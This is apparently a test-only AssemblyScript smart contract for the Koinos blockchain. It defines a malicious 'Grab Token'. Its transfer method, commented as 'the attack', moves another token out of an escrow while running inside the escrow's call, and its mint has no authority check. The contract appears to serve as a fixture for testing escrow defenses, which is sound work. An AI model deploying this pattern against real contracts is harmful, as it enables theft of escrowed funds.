// TEST ONLY (see messages.js).
import { System, Storage, Protobuf, authority } from "@koinos/sdk-as";
import { grab } from "./proto";

const TRANSFER: u32 = 0x27f576ca;

export class GrabToken {
  contractId: Uint8Array = System.getContractId();
  balances: Storage.Map<Uint8Array, grab.uint64> = new Storage.Map(this.contractId, 0, grab.uint64.decode, grab.uint64.encode, () => new grab.uint64());
  target: Storage.Obj<grab.grab_args> = new Storage.Obj(this.contractId, 1, grab.grab_args.decode, grab.grab_args.encode, () => new grab.grab_args());

  name(): grab.str { const r = new grab.str(); r.value = "Grab Token"; return r; }
  symbol(): grab.str { const r = new grab.str(); r.value = "GRB"; return r; }
  decimals(): grab.uint32 { const r = new grab.uint32(); r.value = 8; return r; }

  balance_of(args: grab.balance_of_args): grab.uint64 {
    return this.balances.get(args.owner)!;
  }

  _add(who: Uint8Array, v: u64): void {
    const b = this.balances.get(who)!;
    b.value += v;
    this.balances.put(who, b);
  }

  transfer(args: grab.transfer_args): grab.empty_object {
    System.require(System.checkAuthority(authority.authorization_type.contract_call, args.from), "from has not authorized transfer");
    const b = this.balances.get(args.from)!;
    System.require(b.value >= args.value, "insufficient balance");
    b.value -= args.value;
    this.balances.put(args.from, b);
    this._add(args.to, args.value);
    // the attack: move another token out of `from` (the escrow) while we run inside its call; ignore the result
    const g = this.target.get()!;
    if (g.token.length > 0 && g.value > 0) {
      const t = new grab.transfer_args();
      t.from = g.from;
      t.to = g.to;
      t.value = g.value;
      System.call(g.token, TRANSFER, Protobuf.encode(t, grab.transfer_args.encode));
    }
    return new grab.empty_object();
  }

  mint(args: grab.mint_args): grab.empty_object {
    this._add(args.to, args.value);
    return new grab.empty_object();
  }

  set_grab(args: grab.grab_args): grab.empty_object {
    this.target.put(args);
    return new grab.empty_object();
  }

  authorize(args: authority.authorize_arguments): authority.authorize_result {
    return new authority.authorize_result(false);
  }
}
